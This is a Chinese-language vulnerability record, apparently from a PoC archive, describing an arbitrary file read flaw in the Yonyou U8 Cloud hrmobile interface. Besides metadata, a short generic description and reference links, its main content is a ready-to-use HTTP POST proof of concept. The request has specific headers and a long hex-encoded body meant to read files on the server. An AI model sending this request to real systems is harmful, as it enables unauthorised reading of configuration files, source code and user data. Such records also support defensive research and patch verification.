---
title: 用友 U8 Cloud hrmobile 任意文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 用友
product: 用友U8 Cloud
published: '2025-04-21'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/01ce6007-cdea-4dac-b7d9-0ce9f423cc7e
biupoc_url: https://poc.biu.life/ti/FkRCR8Vs2RkvfIsov92XlKRCVkT9-t7qn5vBJmQ91NTCrNDgVZY5HuZelfnN_BPWU9yQI7keujj6BO2PEnXb843dbWJUkCT6VG4KYg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E6%8E%A5%E5%8F%A3FileServlet%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/6619
- https://mrxn.net/jswz/yonyou-u8cloud-console-loadRes-fileread.html
- https://www.rsrx.net/yongyou/7687.html
- https://cn-sec.com/archives/2622392.html
- https://opc.csdn.net/696e00b1437a6b403369402a.html
---

# 用友 U8 Cloud hrmobile 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/FkRCR8Vs2RkvfIsov92XlKRCVkT9-t7qn5vBJmQ91NTCrNDgVZY5HuZelfnN_BPWU9yQI7keujj6BO2PEnXb843dbWJUkCT6VG4KYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-04-21
- **PoC 状态**：Public

## 描述

文件读取漏洞是指攻击者通过某种方式获取对系统文件的读取权限，从而访问敏感信息，如配置文件、源代码、用户数据等。这种漏洞通常是由于应用程序未正确实施权限控制或者未对用户输入进行充分过滤和验证导致的。

## PoC

```http
POST /u8cloud/hrmobile HTTP/1.1
Content-Type: text/plain
mcode: ssss
language: zh_CN
appcode: 12444
pkcorp: 0001
pkuser: 0001

4F96A911CD5C59F6A15C7E3ACD7968616A55957C0051D39786339CE1A2818670212BE1E9BEDDE8692B1211D74EAA8A79301485F94362ED1BABE47104695C7CD10D8CC66E97E8F5B0E3D25D41E8721E942E02ED95727D8B24A1352F9E9D979A8207D147A03A658DE2EE7696518F5262C8EA373A35F6AED7E0C71F9D0BBEA9B3BEB0F08C5FB05FE50D3FD4770CA7ECACABA7E8C79ACA76F922F8D7AFA0D304E0525E54332EFD559A1AF8E1381BFEA1E54B0625739B79E62049896E7C56D005DA15
```

独立文件：[`pocs/2025/2025_用友-u8-cloud-hrmobile-任意文件读取漏洞.http`](../../pocs/2025/2025_用友-u8-cloud-hrmobile-任意文件读取漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/01ce6007-cdea-4dac-b7d9-0ce9f423cc7e
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-Cloud%E6%8E%A5%E5%8F%A3FileServlet%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://starmap.dbappsecurity.com.cn/info/6619
- https://mrxn.net/jswz/yonyou-u8cloud-console-loadRes-fileread.html
- https://www.rsrx.net/yongyou/7687.html
- https://cn-sec.com/archives/2622392.html
- https://opc.csdn.net/696e00b1437a6b403369402a.html
